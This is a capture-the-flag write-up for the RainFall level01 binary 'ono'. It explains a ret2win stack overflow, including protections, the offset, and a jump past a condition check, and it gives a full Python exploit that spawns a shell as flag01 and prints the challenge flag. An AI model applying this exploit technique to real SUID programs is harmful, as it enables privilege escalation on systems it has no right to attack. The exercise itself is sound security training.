# RainFall level01 — `ono` (ret2win / Code Reuse)

- **Goal**: Exploit the SUID binary `/home/level01/ono` (SUID flag01, uid 1018) to get a shell and read `/home/flag01/.pass`.
- **Flag**: `3309s5bx9kagi0z0qt0erxvivievlh86`
- **Vulnerability**: `read(0, op_id, 256)` in `run_diagnostic` — 256 bytes into a 64-byte buffer (CWE-120).
- **Technique**: overwrite the return address with an address **just past the condition branch** (`0x401292`) inside the binary's own `maintenance_exec`, reusing its `setreuid`+`execl("/bin/sh")`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | No shellcode → reuse existing code (ret2win) |
| PIE | None (0x400000) | `.text` addresses fixed → hardcode `0x401292` |
| CET / IBT | Marked | IBT does not cover `ret` (backward edge) → entering at a non-`endbr64` address is allowed |
| ASLR | Disabled | Addresses fixed |

> ret2win means no libc leak / gadgets needed. One internal address, `0x401292`, is enough.

---

## 2. Vulnerability & Offset

```c
char op_id[64];
read(STDIN_FILENO, op_id, 256);   // up to 256 bytes into a 64-byte buffer
```

```
[rbp-0x40] op_id[64]        = 64
[rbp]      Saved RBP        =  8   (72 so far)
[rbp+0x08] Return Address   =  8   <- target
```

**→ Offset = 72.** (The later `strncpy`/`strncmp` do not hit `exit(1)` because `ctx.retries=3`, so we reach `leave;ret`.)

---

## 3. Why `0x401292` and not `0x401276`

```c
static void maintenance_exec(long code){
    if (code == 0xdeadbeefL) {
        setreuid(geteuid(), geteuid());
        execl("/bin/sh", "sh", NULL);
    }
}
```

```
401276 endbr64 ... 401283 mov [rbp-0x18], rdi   ; store code
401287 mov eax, 0xdeadbeef
40128c cmp [rbp-0x18], rax
401290 jne 4012ca                 ; exit if mismatch
401292 call geteuid@plt           ; [first insn of the if block] <- jump here
4012a2 call setreuid@plt
4012c5 call execl@plt
```

- **Jumping to the function start (`0x401276`)** makes `RDI` (leftover from the preceding `puts`) be treated as `code` → caught by `cmp/jne` → exits.
- **Jumping directly to `0x401292`** skips the prologue and the `cmp/jne` check, running from inside the `if` block.

---

## 4. Exploit

```python
payload = b"A"*72 + p64(0x401292)
```

> ⚠️ **Why a plain pipe (`payload | ono`) fails**: `run_diagnostic` calls `read(0, op_id, 256)` **once**, swallowing both the payload and any shell commands → the spawned `/bin/sh` only gets EOF and dies. You must **send the payload first so `read` consumes it, then feed commands once the shell is up.**

```python
#!/usr/bin/env python3
# ret2win: overflow op_id[64] (offset 72) -> 0x401292 (past cmp/jne in maintenance_exec)
import os, re, subprocess, threading, time
from struct import pack

TARGET, FLAG = "/home/level01/ono", "/home/flag01/.pass"
def p64(v): return pack("<Q", v)
payload = b"A"*72 + p64(0x401292)

out = bytearray(); lock = threading.Lock()
def rdr(s):
    for ch in iter(lambda: s.read(1), b""):
        with lock: out.extend(ch)
def wait_idle(to=3.0, quiet=0.25):              # output stalled => blocked on read()
    last, changed, end = -1, time.time(), time.time()+to
    while time.time() < end:
        with lock: cur = len(out)
        if cur != last: last, changed = cur, time.time()
        elif time.time()-changed >= quiet: return
        time.sleep(0.02)

p = subprocess.Popen([TARGET], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                     stderr=subprocess.STDOUT, bufsize=0)
threading.Thread(target=rdr, args=(p.stdout,), daemon=True).start()

wait_idle(); p.stdin.write(payload); p.stdin.flush()   # read() consumes payload -> /bin/sh
time.sleep(0.4)
drive = b"echo ===SHELL===; id; cat %s; echo ===DONE===\n" % FLAG.encode()
for _ in range(15):
    if p.poll() is not None: break
    try: p.stdin.write(drive); p.stdin.flush()
    except BrokenPipeError: break
    with lock:
        if b"===DONE===" in bytes(out): break
    time.sleep(0.4)
with lock: res = bytes(out)
try: p.kill()
except Exception: pass
m = re.search(rb"[a-z0-9]{32}", res)
print("\n[+] flag01 = %s" % (m.group(0).decode() if m else "FAIL"))
```

**Result:**
```
uid=1018(flag01) gid=1007(level01) ...
3309s5bx9kagi0z0qt0erxvivievlh86
```

---

## 5. Likely Q&A

- **Why `0x401292`?** → The function start hits the `code==0xdeadbeef` check; jumping past it skips the condition entirely.
- **Canary?** → None → overwrite the return address directly at offset 72.
- **Why feed commands separately?** → A single `read(256)` eating payload+commands makes the shell die on EOF.
- **IBT is on — why not blocked?** → IBT does not apply to `ret` (backward edge).

## References
- ret2win: https://ir0nstone.gitbook.io/notes/types/stack/return-to-win
- CWE-120: https://cwe.mitre.org/data/definitions/120.html
